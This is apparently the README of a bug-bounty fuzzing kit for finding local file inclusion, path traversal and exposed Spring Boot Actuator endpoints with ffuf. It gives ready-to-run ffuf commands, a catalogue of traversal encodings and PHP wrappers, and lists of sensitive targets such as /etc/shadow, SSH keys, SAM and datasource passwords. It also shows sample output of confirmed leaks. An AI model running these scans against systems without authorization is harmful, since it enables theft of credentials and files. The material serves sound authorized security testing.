# LFI + Spring Boot Actuator Fuzzing Kit

A wordlist + verification toolkit for hunting Local File Inclusion / path-traversal
and Spring Boot Actuator exposure with `ffuf`. Built from PayloadsAllTheThings,
HackTricks, SecLists (Jhaddix) and public bug-bounty reports.

> ⚠️ **Authorized testing only.** Use only against assets that are in scope for a bug
> bounty program, or systems you own or have explicit written permission to test.
> Unauthorized scanning is illegal in most jurisdictions.

---

## Contents

| File | Lines | Purpose |
|------|------:|---------|
| **`lfi_params_complete.txt`** | 207,500 | **Recommended** LFI list. Full encoding matrix + wrappers, as `param=value`. Fuzz at `host/?FUZZ`. |
| **`actuator_paths.txt`** | 3,422 | Spring Boot endpoint **paths**. Fuzz at `host/FUZZ`. |
| **`verify_hits.sh`** | — | Confirms true positives by matching response bodies against disclosure signatures. |
| `actuator_lfi_params.txt` | 290,314 | *Original* combined LFI + actuator-as-value list (kept for reference). |
| `lfi_params.txt` | 193,488 | *Original* LFI-only list (superseded by `lfi_params_complete.txt`). |

**Which files should I use?** For most work: `lfi_params_complete.txt` for LFI, and
`actuator_paths.txt` for actuator. The two originals are kept so nothing is lost, but
`lfi_params_complete.txt` covers everything they did plus the gaps they missed.

---

## Requirements

- [`ffuf`](https://github.com/ffuf/ffuf)
- `bash`, `curl`, `xargs`, `grep` — standard on Linux, macOS, or WSL
- `jq` (optional) — for turning ffuf JSON output into a URL list

---

## The workflow

```
   targets ──▶ [1] ffuf fuzz ──▶ candidates.txt ──▶ [2] verify_hits.sh ──▶ confirmed.txt ──▶ manual review
```

1. **Fuzz** with ffuf to find URLs that respond (status filter only — noisy).
2. **Verify** with `verify_hits.sh` to keep only URLs whose body actually leaks data.
3. **Manually confirm** each hit before reporting.

---

## 1. Fuzzing with ffuf

### 1a. LFI — one target

Entries are full `key=value` pairs, so `FUZZ` goes **after the `?`**:

```bash
ffuf -u 'https://target.com/?FUZZ' \
     -w lfi_params_complete.txt:FUZZ \
     -mc 200 -c -rate 50 -t 100 \
     -o ffuf_out.json -of json
```

### 1b. LFI — many targets (clusterbomb)

Two `-w` flags require a mode; `clusterbomb` tries every URL × every payload:

```bash
ffuf -u 'URL/?FUZZ' \
     -w urls.txt:URL \
     -w lfi_params_complete.txt:FUZZ \
     -mode clusterbomb \
     -mc 200 -c -rate 50 -t 100 \
     -o ffuf_out.json -of json
```

### 1c. Actuator — fuzz the PATH, not a value

Spring Actuator lives on the URL path, so target `host/FUZZ`:

```bash
ffuf -u 'https://target.com/FUZZ' \
     -w actuator_paths.txt:FUZZ \
     -mc 200,401,403 -c -rate 50 -t 100 \
     -o actuator_out.json -of json
```

`-mc 200,401,403` because a locked-down actuator often returns 401/403 — still worth
knowing it's there.

### Useful ffuf flags

| Flag | Why |
|------|-----|
| `-mc all -fs 0` | catch leaks that return a non-200 status; filter empties yourself |
| `-fw N` / `-fs N` | filter the baseline "not found" page by word/size count |
| `-H 'Authorization: Bearer <token>'` | authenticated fuzzing |
| `-x http://127.0.0.1:8080` | route through Burp |
| `-t 100 -rate 50` | 100 threads capped at 50 req/s (tune per target / WAF) |

> ⚠️ **Do NOT add `-enc FUZZ:urlencode`.** The payloads are already URL-encoded where
> needed and ffuf sends `FUZZ` raw by default. Re-encoding double-encodes every payload
> and breaks them.

### Turn ffuf output into a URL list

```bash
# from JSON
jq -r '.results[].url' ffuf_out.json > candidates.txt

# or capture matched URLs directly, no JSON
ffuf -u 'https://target.com/?FUZZ' -w lfi_params_complete.txt:FUZZ -mc 200 -s > candidates.txt
```

`candidates.txt` = one full URL per line — the input for step 2.

---

## 2. Confirming true positives

ffuf only knows the HTTP status. `verify_hits.sh` refetches each URL and reports a hit
**only when the body actually contains sensitive data**, killing the 200-OK / soft-404
noise fuzzers produce.

```bash
chmod +x verify_hits.sh
./verify_hits.sh -i candidates.txt -o confirmed.txt
```

### Options

| Flag | Meaning | Default |
|------|---------|---------|
| `-i FILE` | input URL list (one per line) — **required** | — |
| `-o FILE` | write confirmed hits here | `confirmed_hits.txt` |
| `-t N` | concurrent workers | `30` |
| `-T N` | per-request timeout (seconds) | `10` |
| `-H HDR` | extra header, repeatable (e.g. auth) | — |
| `-x URL` | proxy (e.g. `http://127.0.0.1:8080`) | — |
| `-k` | ignore TLS certificate errors | off |
| `-v` | also print `[miss]` lines | off |

### Examples

```bash
# authenticated, through Burp, ignore bad certs, 40 workers
./verify_hits.sh -i candidates.txt -o confirmed.txt \
    -H 'Authorization: Bearer eyJ...' -x http://127.0.0.1:8080 -k -t 40

# verbose — show everything it checked
./verify_hits.sh -i candidates.txt -v
```

### Output

Terminal shows coloured `[CONFIRMED] [status] SIGNATURE url`.
`confirmed.txt` is tab-separated for easy parsing:

```
200	LFI:/etc/passwd	https://target.com/?file=../../../../etc/passwd
200	ACTUATOR:/env(property)	https://target.com/actuator/env/spring.datasource.password
```

Filter it further, e.g. only actuator hits:

```bash
grep 'ACTUATOR' confirmed.txt | cut -f3
```

---

## What the payloads cover

### Encoding / bypass matrix (`lfi_params_complete.txt`)

Classic `../` (+ leading-slash `/../`), `....//`, `..////`, single-encoded `..%2f` and
`%2e%2e%2f`, double-encoded `..%252f` and `%252e%252e%252f`, overlong UTF-8 dot `%c0%ae`
and slash `%c0%af`, 16-bit `%c1%9c`, 3-byte overlong `%e0%80%ae`, backslash `/%5C..`,
Windows `..\` and `..\/`, Tomcat semicolon `..;/`, null-byte `%00`/`%2500` (+ `.php`/`.jpg`),
path truncation (trailing dots/slashes), `php://filter` base64/rot13/iconv chains,
`data://`, `php://input`, `phar://`, `glob://`, `zip://`, `expect://`, `file://`.

### Target files

`/etc/passwd`, `/etc/shadow`, `/proc/version`, `/proc/self/{environ,cmdline,status,maps}`,
Apache/Nginx/auth logs, SSH keys (`id_rsa`/`id_dsa`/`id_ecdsa`/`authorized_keys`/`known_hosts`),
Windows (`win.ini`, `boot.ini`, `system32/config/SAM`, `applicationHost.config`), and app
secrets (`wp-config.php`, `.env`, `web.xml`, `application.properties`/`.yml`,
`configuration.php`, `settings.py`, `.git/config`, `my.cnf`, `tomcat-users.xml`).

### Actuator endpoints (`actuator_paths.txt`)

Boot 2/3 `/actuator/*` and Boot 1.x bare names, under default and custom base-paths
(`manage/`, `management/`, `admin/`, `monitoring/`…): `env` (+ single-property reads like
`spring.datasource.password`), `health`, `info`, `beans`, `configprops`, `mappings`,
`metrics`, `httptrace`, `threaddump`, `heapdump`, `loggers`, `prometheus`, `gateway/routes`,
`jolokia` (+ read/list/exec gadgets), `scheduledtasks`, `shutdown`, `refresh`, and more.

### Verifier signatures

`/etc/passwd`, `/etc/shadow` (distinguished from passwd), passwd via rot13 filter,
`/proc/version`, `/proc/self/environ`, Windows `.ini`/`boot.ini`/SAM, SSH private keys,
base64 source leaks (incl. HTML-wrapped); and actuator `_links` index, `/env` (full +
single-property), `/health`, `/beans`, `/mappings`, `/configprops`, `/metrics`, `/httptrace`,
`/threaddump`, `/loggers`, `/heapdump`, `/prometheus`, `/info`, `/gateway/routes`, `jolokia`,
and misc endpoints (scheduledtasks/caches/conditions/flyway/liquibase/quartz/auditevents).

---

## Known limitations (be realistic)

- **Injection point.** The `param=value` model fuzzes query-string parameters only. It does
  **not** reach path-segment, POST-body, JSON, or HTTP-header injection points — use Burp
  Intruder or a custom script for those.
- **Volume vs. rate.** These lists are large (100k–290k lines). At `-rate 50` a full run is
  1–3 hours *per injection point per target*, and is WAF/ban-prone. Narrow the list (grep out
  only the targets/encodings you need) once you have a suspected parameter.
- **Pre-encoded payloads.** Great with default ffuf, but they break if you enable ffuf
  URL-encoding — see the warning above.
- **No LFI→RCE.** Log poisoning, `session.upload_progress`, `/proc/self/environ` User-Agent
  injection, and php filter-chain RCE all need request-body/header control a value wordlist
  can't carry. This kit finds and confirms disclosure; escalation is a manual follow-up.
- **Verifier is GET-only.** POST-only actuator endpoints (`shutdown`, `refresh`) are
  discovered but not exercised — by design.

---

## Sources

- PayloadsAllTheThings — File Inclusion: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/README.md
- HackTricks — File Inclusion / Path Traversal: https://hacktricks.wiki/en/pentesting-web/file-inclusion/index.html
- SecLists — LFI-Jhaddix.txt: https://github.com/danielmiessler/SecLists/blob/master/Fuzzing/LFI/LFI-Jhaddix.txt
- YesWeHack — Practical guide to path traversal: https://www.yeswehack.com/learn-bug-bounty/practical-guide-path-traversal-attacks
